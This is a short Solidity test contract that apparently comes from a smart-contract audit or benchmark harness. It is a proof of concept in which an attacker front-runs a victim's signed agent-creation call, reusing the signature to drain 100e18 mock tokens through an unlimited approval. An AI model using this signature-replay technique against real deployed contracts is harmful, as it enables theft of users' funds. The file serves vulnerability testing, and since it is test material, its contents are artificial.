// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_394_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        string memory base64Proposal = "test base64 proposal";
        string memory serverURL = "http://example.com";
        (bytes memory signature, address signer) = generateSignature(projectId, base64Proposal, serverURL);
        address attacker = address(0xBEEF);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayment(signer);

        uint256 beforeBal = mockToken.balanceOf(signer);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, workerAddress, serverURL, address(mockToken), signature
        );
        uint256 afterBal = mockToken.balanceOf(signer);
        assertEq(beforeBal - afterBal, 100e18, "victim did not lose funds");
    }

    function _setupPayment(address signer) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
